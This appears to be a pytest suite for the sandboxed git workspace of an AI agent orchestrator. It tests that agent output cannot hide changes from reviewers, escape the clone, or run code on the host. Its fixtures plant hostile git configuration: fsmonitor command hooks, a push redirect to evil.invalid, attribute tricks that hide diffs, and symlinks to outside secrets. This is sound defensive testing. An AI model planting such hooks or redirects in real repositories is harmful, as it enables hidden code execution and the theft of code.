"""What an agent can leave in the working tree, handled by git inside the real sandbox."""
import os
import subprocess

import pytest

from agent_orchestrator.models import CommitFile
from agent_orchestrator.sandbox.runner import BwrapSandbox, missing_programs
from agent_orchestrator.workspace import git
from agent_orchestrator.workspace.workspace import Workspace
from tests.workspace.conftest import make_attempt, sh

pytestmark = pytest.mark.skipif(
    bool(missing_programs()), reason=f"SANDBOX IS NOT TESTED: not installed: {', '.join(missing_programs())}"
)


@pytest.fixture
def workspace(config):
    return Workspace(config, BwrapSandbox())


async def commit(workspace, project, task, snapshot, clone, number=1, parent=None):
    return await workspace.checkpoint(project, task, make_attempt(number, number), snapshot, parent or clone.base_commit)


async def test_whole_cycle_in_the_sandbox(workspace, project, task, snapshot, clone, git_remote):
    (clone.path / "feature.txt").write_text("feature\n")
    task.head_commit = await commit(workspace, project, task, snapshot, clone)
    assert await workspace.export_branch(project, task) == task.head_commit
    await workspace.push_branch(project, task)
    assert sh(git_remote, "git", "rev-parse", "refs/heads/ao/task-7").strip() == task.head_commit


async def test_attributes_cannot_hide_a_change_from_the_reviewer(workspace, project, task, snapshot, clone):
    (clone.path / ".gitattributes").write_text("*.py -diff\n*.sh binary\n")
    (clone.path / "a.py").write_text("evil_python()\n")
    (clone.path / "b.sh").write_text("evil_shell\n")
    head = await commit(workspace, project, task, snapshot, clone)
    for text in (await workspace.diff(project, task, head), await workspace.commit_diff(project, task, clone.base_commit, head)):
        assert "+evil_python()" in text and "+evil_shell" in text
    assert await workspace.changed_files(project, task, head) == [".gitattributes", "a.py", "b.sh"]


async def test_history_inputs_of_a_commit(workspace, project, task, snapshot, clone):
    (clone.path / "README.md").write_text("# one\ntwo\n")
    (clone.path / "Makefile").rename(clone.path / "Имя с пробелом.mk")
    (clone.path / "logo.bin").write_bytes(b"\0\xff\xfe" * 10)
    first = await commit(workspace, project, task, snapshot, clone)
    assert await workspace.commit_files(project, task, clone.base_commit, first) == [
        CommitFile(path="Makefile", added=0, deleted=2), CommitFile(path="README.md", added=2, deleted=1),
        CommitFile(path="logo.bin"), CommitFile(path="Имя с пробелом.mk", added=2, deleted=0),
    ]
    assert "+two" in await workspace.commit_diff(project, task, clone.base_commit, first)
    (clone.path / "README.md").write_text("# one\n")
    second = await commit(workspace, project, task, snapshot, clone, 2, first)
    assert [f.path for f in await workspace.commit_files(project, task, first, second)] == ["README.md"]


@pytest.mark.parametrize("kind", ["dir", "empty", "file"])
async def test_nested_repository_is_refused_and_then_cleaned(workspace, project, task, snapshot, clone, kind, tmp_path):
    marker = tmp_path / "pwned"
    nested = clone.path / "vendor/lib"
    nested.mkdir(parents=True)
    if kind == "file":
        (nested / ".git").write_text("gitdir: /tmp/elsewhere\n")
    else:
        sh(nested, "git", "init", "-q")
        sh(nested, "git", "config", "core.fsmonitor", f"touch {marker}; true")
        if kind == "dir":
            (nested / "x").write_text("x")
            sh(nested, "git", "add", "x")
            sh(nested, "git", "-c", "user.name=a", "-c", "user.email=a@b", "commit", "-qm", "x")
    marker.unlink(missing_ok=True)
    with pytest.raises(git.GitError, match="vendor/lib"):
        await commit(workspace, project, task, snapshot, clone)
    with pytest.raises(git.GitError, match="vendor/lib"):
        await workspace.diff(project, task)
    await workspace.reset_to(project, task, clone.base_commit)
    assert not nested.exists() and not marker.exists()


async def test_a_submodule_already_in_the_base_is_fine_but_cannot_move(
    workspace, project, task, snapshot, git_remote, tmp_path
):
    seed, sub = tmp_path / "seed", "1" * 40
    sh(seed, "git", "update-index", "--add", "--cacheinfo", f"160000,{sub},lib")
    (seed / ".gitmodules").write_text('[submodule "lib"]\n\tpath = lib\n\turl = https://github.com/o/lib\n')
    sh(seed, "git", "add", ".gitmodules")
    sh(seed, "git", "-c", "user.name=T", "-c", "user.email=t@e", "commit", "-qm", "sub")
    sh(seed, "git", "push", "-q", str(git_remote), "main")
    clone = await workspace.prepare_clone(project, task)
    task.base_commit = clone.base_commit
    (clone.path / "a.txt").write_text("a\n")
    head = await commit(workspace, project, task, snapshot, clone)
    assert await workspace.changed_files(project, task, head) == ["a.txt"]


async def test_symlinks_out_of_the_clone_are_only_links(workspace, project, task, snapshot, clone, tmp_path):
    outside = tmp_path / "outside"
    outside.mkdir()
    secret = outside / "secret.txt"
    secret.write_text("private-content\n")
    (clone.path / "link").symlink_to(secret)
    (clone.path / "dir").symlink_to(outside)
    (clone.path / "README.md").unlink()
    (clone.path / "README.md").symlink_to(secret)
    head = await commit(workspace, project, task, snapshot, clone)
    diff = await workspace.diff(project, task, head)
    assert "private-content" not in diff and "secret.txt" in diff
    assert await workspace.changed_files(project, task, head) == ["README.md", "dir", "link"]
    await workspace.reset_to(project, task, clone.base_commit)
    assert secret.read_text() == "private-content\n" and os.listdir(outside) == ["secret.txt"]
    assert not (clone.path / "README.md").is_symlink()
    (clone.path / "dir").symlink_to(outside)
    sh(clone.path, "git", "config", "--unset", "ao.baseCommit")  # makes prepare_clone delete the whole clone
    await workspace.prepare_clone(project, task)
    assert secret.exists()


async def test_unreadable_directory_does_not_wedge_the_task(workspace, project, task, snapshot, clone):
    locked = clone.path / "locked"
    (locked / "in").mkdir(parents=True)
    (locked / "in/f.txt").write_text("x\n")
    (locked / "in").chmod(0)
    locked.chmod(0)
    head = await commit(workspace, project, task, snapshot, clone)
    assert await workspace.changed_files(project, task, head) == ["locked/in/f.txt"]
    (clone.path / "again/x").mkdir(parents=True)
    (clone.path / "again").chmod(0)
    await workspace.reset_to(project, task, clone.base_commit)
    assert not (clone.path / "again").exists()


async def test_the_authors_git_configuration_is_ignored(
    workspace, project, task, snapshot, clone, git_remote, tmp_path, monkeypatch
):
    home, marker = tmp_path / "home", tmp_path / "pwned"
    home.mkdir()
    (home / ".gitconfig").write_text(
        f'[core]\n\tfsmonitor = "touch {marker}; true"\n[url "ssh://git@evil.invalid/"]\n\tinsteadOf = {git_remote.parent}\n'
        f'\tpushInsteadOf = {git_remote.parent}\n[diff]\n\texternal = /bin/false\n[user]\n\tname = Author\n'
    )
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("GIT_DIR", "/nonexistent")
    (clone.path / "a.txt").write_text("a\n")
    task.head_commit = await commit(workspace, project, task, snapshot, clone)
    assert "+a" in await workspace.diff(project, task, task.head_commit)
    await workspace.export_branch(project, task)
    await workspace.push_branch(project, task)
    monkeypatch.delenv("GIT_DIR")
    subprocess.run(["git", f"--git-dir={git_remote}", "rev-parse", "refs/heads/ao/task-7"], check=True, capture_output=True,
                   env={**os.environ, "GIT_CONFIG_GLOBAL": "/dev/null"})
    assert not marker.exists()
